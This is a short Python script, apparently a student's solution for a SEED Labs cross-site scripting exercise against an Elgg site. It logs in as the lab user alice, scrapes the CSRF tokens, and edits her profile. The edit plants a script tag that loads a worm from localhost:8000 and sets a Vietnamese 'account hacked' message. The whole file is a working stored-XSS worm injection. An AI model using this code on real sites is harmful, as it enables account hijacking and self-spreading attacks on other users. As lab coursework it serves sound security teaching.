import re, sys, requests
sys.stdout.reconfigure(encoding="utf-8")
BASE = "http://www.seed-server.com"
WORM_URL = "http://localhost:8000/worm.js"
PAYLOAD = '<script src="{}"></script>'.format(WORM_URL)
HACK = "Tài khoản này đã bị Hack bởi 23001913"

s = requests.Session()
r = s.get(BASE + "/login", timeout=15)
def hidden(html, name):
    m = re.search(r'name="%s"[^>]*value="([^"]*)"' % re.escape(name), html)
    return m.group(1) if m else None
ts, tk = hidden(r.text, "__elgg_ts"), hidden(r.text, "__elgg_token")
s.post(BASE + "/action/login", data={"__elgg_ts": ts, "__elgg_token": tk,
    "username": "alice", "password": "seedalice"}, timeout=15)

r = s.get(BASE + "/profile/alice/edit", timeout=15)
ts = hidden(r.text, "__elgg_ts"); tk = hidden(r.text, "__elgg_token")
guid = hidden(r.text, "guid")
name = re.search(r'name="name"[^>]*value="([^"]*)"', r.text)
r2 = s.post(BASE + "/action/profile/edit", data={
    "guid": guid, "name": name.group(1) if name else "Alice",
    "briefdescription": PAYLOAD, "accesslevel[briefdescription]": "2",
    "description": HACK, "accesslevel[description]": "2",
    "__elgg_ts": ts, "__elgg_token": tk}, timeout=15)
print("POST edit:", r2.status_code)
